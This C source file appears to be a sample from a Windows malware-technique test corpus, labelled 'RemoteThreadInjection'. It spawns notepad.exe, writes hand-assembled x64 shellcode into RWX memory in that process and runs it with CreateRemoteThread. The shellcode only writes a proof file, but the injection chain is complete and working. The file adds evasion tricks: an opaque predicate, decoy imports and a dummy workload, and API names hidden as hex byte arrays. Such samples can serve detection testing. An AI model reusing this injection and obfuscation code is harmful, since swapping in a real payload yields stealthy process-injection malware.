
#include "../shared/c1_proof.h"
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>

#define SAMPLE_ID      "g1_02_remote_thread"
#define TECHNIQUE_NAME "RemoteThreadInjection"

#define OFFSET_STUB       0x000
#define OFFSET_PARAMS     0x100
#define OFFSET_FILEPATH   0x200
#define OFFSET_PROOFSTR   0x300

typedef struct _REMOTE_PARAMS {
    UINT_PTR pfnCreateFileA;      // offset 0x00
    UINT_PTR pfnWriteFile;        // offset 0x08
    UINT_PTR pfnCloseHandle;      // offset 0x10
    UINT_PTR pfnExitThread;       // offset 0x18
    UINT_PTR pProofFilePath;      // offset 0x20
    UINT_PTR pProofString;        // offset 0x28
    DWORD    dwProofStringLen;    // offset 0x30
    DWORD    dwBytesWritten;      // offset 0x34
} REMOTE_PARAMS;


static const unsigned char g_RemoteStubX64[] = {
    0x48, 0x83, 0xEC, 0x48,                         // sub rsp, 0x48
    0x48, 0x89, 0xCB,                               // mov rbx, rcx
    0x48, 0x8B, 0x4B, 0x20,                         // mov rcx, [rbx + 0x20] (filePath)
    0xBA, 0x00, 0x00, 0x00, 0x40,                   // mov edx, 0x40000000 (GENERIC_WRITE)
    0x45, 0x31, 0xC0,                               // xor r8d, r8d (share = 0)
    0x45, 0x31, 0xC9,                               // xor r9d, r9d (sec = NULL)
    0xC7, 0x44, 0x24, 0x20, 0x02, 0x00, 0x00, 0x00, // mov dword ptr [rsp + 0x20], 2 (CREATE_ALWAYS)
    0xC7, 0x44, 0x24, 0x28, 0x80, 0x00, 0x00, 0x00, // mov dword ptr [rsp + 0x28], 0x80 (NORMAL)
    0x48, 0xC7, 0x44, 0x24, 0x30, 0x00, 0x00, 0x00, 0x00, // mov qword ptr [rsp + 0x30], 0
    0xFF, 0x13,                                     // call [rbx] (pfnCreateFileA)
    0x48, 0x83, 0xF8, 0xFF,                         // cmp rax, -1
    0x74, 0x24,                                     // je to exit (+0x24 bytes)
    0x49, 0x89, 0xC4,                               // mov r12, rax (hFile)
    0x4C, 0x89, 0xE1,                               // mov rcx, r12 (hFile)
    0x48, 0x8B, 0x53, 0x28,                         // mov rdx, [rbx + 0x28] (proofStr)
    0x44, 0x8B, 0x43, 0x30,                         // mov r8d, [rbx + 0x30] (strLen)
    0x4C, 0x8D, 0x4B, 0x34,                         // lea r9, [rbx + 0x34] (&bytesWritten)
    0x48, 0xC7, 0x44, 0x24, 0x20, 0x00, 0x00, 0x00, 0x00, // mov qword ptr [rsp + 0x20], 0
    0xFF, 0x53, 0x08,                               // call [rbx + 0x08] (pfnWriteFile)
    0x4C, 0x89, 0xE1,                               // mov rcx, r12 (hFile)
    0xFF, 0x53, 0x10,                               // call [rbx + 0x10] (pfnCloseHandle)
    0x31, 0xC9,                                     // xor ecx, ecx (exitCode = 0)
    0xFF, 0x53, 0x18,                               // call [rbx + 0x18] (pfnExitThread)
    0x48, 0x83, 0xC4, 0x48,                         // add rsp, 0x48
    0xC3                                            // ret
};

static int format_c1_proof_string(const char *sample_id, const char *technique, char *out_buf, size_t buf_size)
{
    SYSTEMTIME st;
    FILETIME ft;
    GetSystemTime(&st);
    SystemTimeToFileTime(&st, &ft);
    uint64_t wt = ((uint64_t)ft.dwHighDateTime << 32) | ft.dwLowDateTime;
    uint64_t unix_ts = (wt - 116444736000000000ULL) / 10000000ULL;

    char chk_input[256];
    snprintf(chk_input, sizeof(chk_input), "%s|%llu", sample_id, (unsigned long long)unix_ts);
    uint32_t checksum = c1_crc32(chk_input, strlen(chk_input));

    return snprintf(out_buf, buf_size, "%s|%s|%llu|%08x\n",
                    sample_id, technique, (unsigned long long)unix_ts, checksum);
}

typedef DWORD (WINAPI *pfn_WaitForSingleObject_t)(HANDLE, DWORD);
typedef BOOL (WINAPI *pfn_CloseHandle_t)(HANDLE);
typedef VOID (WINAPI *pfn_Sleep_t)(DWORD);

static void _native_workload_102(void) {
    /* NATIVE_BENIGN_WORKLOAD */
    volatile unsigned int buf[8] = {0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88};
    volatile unsigned int sum = 0;
    for (int i = 0; i < 8; i++) {
        sum = (sum << 3) ^ (buf[i] + (i * 17));
    }
}

int main(void)
{
    /* NATIVE_OPAQUE_PREDICATE */
    volatile int _native_cond = (sizeof(void*) >= 4);
    if (!_native_cond) return 0;

    /* NATIVE_BENIGN_IAT */
    SYSTEM_INFO _native_si;
    GetSystemInfo(&_native_si);
    volatile DWORD _native_page_size = _native_si.dwPageSize;
    (void)_native_page_size;

    _native_workload_102();

    /* NATIVE_DYNAMIC_API_RESOLVED */
    char s_k32[] = {0x6b, 0x65, 0x72, 0x6e, 0x65, 0x6c, 0x33, 0x32, 0x2e, 0x64, 0x6c, 0x6c, 0x00};
    HMODULE h_k32 = LoadLibraryA(s_k32);
    if (!h_k32) return 1;
    char s_WaitForSingleObject[] = {0x57, 0x61, 0x69, 0x74, 0x46, 0x6f, 0x72, 0x53, 0x69, 0x6e, 0x67, 0x6c, 0x65, 0x4f, 0x62, 0x6a, 0x65, 0x63, 0x74, 0x00};
    pfn_WaitForSingleObject_t pfn_WaitForSingleObject = (pfn_WaitForSingleObject_t)GetProcAddress(h_k32, s_WaitForSingleObject);
    if (!pfn_WaitForSingleObject) return 1;
    char s_CloseHandle[] = {0x43, 0x6c, 0x6f, 0x73, 0x65, 0x48, 0x61, 0x6e, 0x64, 0x6c, 0x65, 0x00};
    pfn_CloseHandle_t pfn_CloseHandle = (pfn_CloseHandle_t)GetProcAddress(h_k32, s_CloseHandle);
    if (!pfn_CloseHandle) return 1;
    char s_Sleep[] = {0x53, 0x6c, 0x65, 0x65, 0x70, 0x00};
    pfn_Sleep_t pfn_Sleep = (pfn_Sleep_t)GetProcAddress(h_k32, s_Sleep);
    if (!pfn_Sleep) return 1;

    printf("[*] Starting %s (%s)...\n", SAMPLE_ID, TECHNIQUE_NAME);

    HMODULE hKernel32 = GetModuleHandleA("kernel32.dll");
    if (!hKernel32) {
        fprintf(stderr, "[-] Failed to obtain kernel32.dll handle.\n");
        return EXIT_FAILURE;
    }

    UINT_PTR pfnCreateFileA = (UINT_PTR)GetProcAddress(hKernel32, "CreateFileA");
    UINT_PTR pfnWriteFile   = (UINT_PTR)GetProcAddress(hKernel32, "WriteFile");
    UINT_PTR pfnCloseHandle = (UINT_PTR)GetProcAddress(hKernel32, "CloseHandle");
    UINT_PTR pfnExitThread  = (UINT_PTR)GetProcAddress(hKernel32, "ExitThread");

    if (!pfnCreateFileA || !pfnWriteFile || !pfnCloseHandle || !pfnExitThread) {
        fprintf(stderr, "[-] Failed to resolve required Win32 APIs from kernel32.\n");
        return EXIT_FAILURE;
    }

    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
    memset(&si, 0, sizeof(si));
    memset(&pi, 0, sizeof(pi));
    si.cb = sizeof(si);

    char targetCmd[] = "notepad.exe";
    if (!CreateProcessA(NULL, targetCmd, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi)) {
        fprintf(stderr, "[-] Failed to spawn target process: %lu\n", GetLastError());
        return EXIT_FAILURE;
    }
    printf("[+] Target process spawned (PID: %lu, handle: %p)\n", pi.dwProcessId, pi.hProcess);

    pfn_Sleep(300);

    const SIZE_T remoteAllocSize = 4096;
    LPVOID pRemoteBase = VirtualAllocEx(
        pi.hProcess,
        NULL,
        remoteAllocSize,
        MEM_COMMIT | MEM_RESERVE,
        PAGE_EXECUTE_READWRITE
    );
    if (!pRemoteBase) {
        fprintf(stderr, "[-] VirtualAllocEx failed: %lu\n", GetLastError());
        TerminateProcess(pi.hProcess, 1);
        pfn_CloseHandle(pi.hThread);
        pfn_CloseHandle(pi.hProcess);
        return EXIT_FAILURE;
    }
    printf("[+] Allocated remote memory in PID %lu at: 0x%p\n", pi.dwProcessId, pRemoteBase);

    char proofFilePath[] = C1_PROOF_PATH;
    char proofString[512] = {0};
    int proofLen = format_c1_proof_string(SAMPLE_ID, TECHNIQUE_NAME, proofString, sizeof(proofString));

    REMOTE_PARAMS params;
    memset(&params, 0, sizeof(params));
    params.pfnCreateFileA   = pfnCreateFileA;
    params.pfnWriteFile     = pfnWriteFile;
    params.pfnCloseHandle   = pfnCloseHandle;
    params.pfnExitThread    = pfnExitThread;
    params.pProofFilePath   = (UINT_PTR)((BYTE *)pRemoteBase + OFFSET_FILEPATH);
    params.pProofString     = (UINT_PTR)((BYTE *)pRemoteBase + OFFSET_PROOFSTR);
    params.dwProofStringLen = (DWORD)proofLen;
    params.dwBytesWritten   = 0;

    SIZE_T written = 0;
    WriteProcessMemory(pi.hProcess, (BYTE *)pRemoteBase + OFFSET_STUB,
                       g_RemoteStubX64, sizeof(g_RemoteStubX64), &written);
    WriteProcessMemory(pi.hProcess, (BYTE *)pRemoteBase + OFFSET_PARAMS,
                       &params, sizeof(params), &written);
    WriteProcessMemory(pi.hProcess, (BYTE *)pRemoteBase + OFFSET_FILEPATH,
                       proofFilePath, sizeof(proofFilePath), &written);
    WriteProcessMemory(pi.hProcess, (BYTE *)pRemoteBase + OFFSET_PROOFSTR,
                       proofString, (SIZE_T)proofLen, &written);

    printf("[+] Injected execution stub and parameters into remote process.\n");

    DWORD remoteThreadId = 0;
    HANDLE hRemoteThread = CreateRemoteThread(
        pi.hProcess,
        NULL,
        0,
        (LPTHREAD_START_ROUTINE)((BYTE *)pRemoteBase + OFFSET_STUB),
        (LPVOID)((BYTE *)pRemoteBase + OFFSET_PARAMS),
        0,
        &remoteThreadId
    );
    if (!hRemoteThread) {
        fprintf(stderr, "[-] CreateRemoteThread failed: %lu\n", GetLastError());
        VirtualFreeEx(pi.hProcess, pRemoteBase, 0, MEM_RELEASE);
        TerminateProcess(pi.hProcess, 1);
        pfn_CloseHandle(pi.hThread);
        pfn_CloseHandle(pi.hProcess);
        return EXIT_FAILURE;
    }
    printf("[+] Remote thread created (TID: %lu). Waiting for execution...\n", remoteThreadId);

    pfn_WaitForSingleObject(hRemoteThread, 5000);
    pfn_CloseHandle(hRemoteThread);

    DWORD fileAttr = GetFileAttributesA(C1_PROOF_PATH);
    BOOL verified = (fileAttr != INVALID_FILE_ATTRIBUTES);

    VirtualFreeEx(pi.hProcess, pRemoteBase, 0, MEM_RELEASE);
    TerminateProcess(pi.hProcess, 0);
    pfn_CloseHandle(pi.hThread);
    pfn_CloseHandle(pi.hProcess);

    if (!verified) {
        fprintf(stderr, "[-] Proof file %s not found after remote thread execution!\n", C1_PROOF_PATH);
        return EXIT_FAILURE;
    }

    printf("[+] Remote thread injection executed successfully. Proof verified.\n");
    return EXIT_SUCCESS;
}
